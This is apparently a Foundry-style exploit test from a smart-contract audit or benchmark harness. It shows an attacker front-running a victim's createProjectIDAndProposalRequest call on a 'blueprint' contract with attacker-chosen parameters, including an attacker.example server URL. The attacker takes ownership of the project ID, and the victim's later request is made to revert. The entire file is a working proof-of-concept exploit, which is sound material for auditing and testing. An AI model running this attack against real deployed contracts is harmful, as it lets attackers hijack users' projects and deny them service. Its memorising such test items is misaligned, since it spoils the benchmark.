// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_334_L06b1_r3 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        bytes32 baselineProject = keccak256("victim-project-before");
        bytes32 targetProject = keccak256("victim-project-frontrun");

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        // Legitimate baseline operation must succeed (fresh projectId).
        vm.prank(victim);
        bool okBefore = _probe(
            "createProjectIDAndProposalRequest",
            address(blueprint),
            abi.encodeCall(
                blueprint.createProjectIDAndProposalRequest,
                (baselineProject, "base64RecParam-before", "https://server.example")
            )
        );
        assertTrue(okBefore, "baseline legitimate request failed");

        // Attacker front-runs the victim's pending targetProject with attacker-chosen params.
        vm.prank(attacker);
        blueprint.createProjectIDAndProposalRequest(
            targetProject, "attacker-base64RecParam", "https://attacker.example"
        );

        // Attacker now owns the project and its requestID.
        assertEq(blueprint.getLatestUserProjectID(attacker), targetProject, "attacker did not claim project");
        assertTrue(
            blueprint.getLatestProposalRequestID(attacker) != bytes32(0),
            "attacker requestID not recorded"
        );
        assertTrue(
            blueprint.getLatestUserProjectID(victim) != targetProject,
            "victim unexpectedly owns target project"
        );

        // Victim's fresh operation with the same projectId now reverts.
        vm.prank(victim);
        bool okAfter = _probe(
            "createProjectIDAndProposalRequest",
            address(blueprint),
            abi.encodeCall(
                blueprint.createProjectIDAndProposalRequest,
                (targetProject, "base64RecParam-victim", "https://server.example")
            )
        );
        assertFalse(okAfter, "victim request unexpectedly succeeded after front-run");

        _impact("dos_blocked", 1);
    }
}
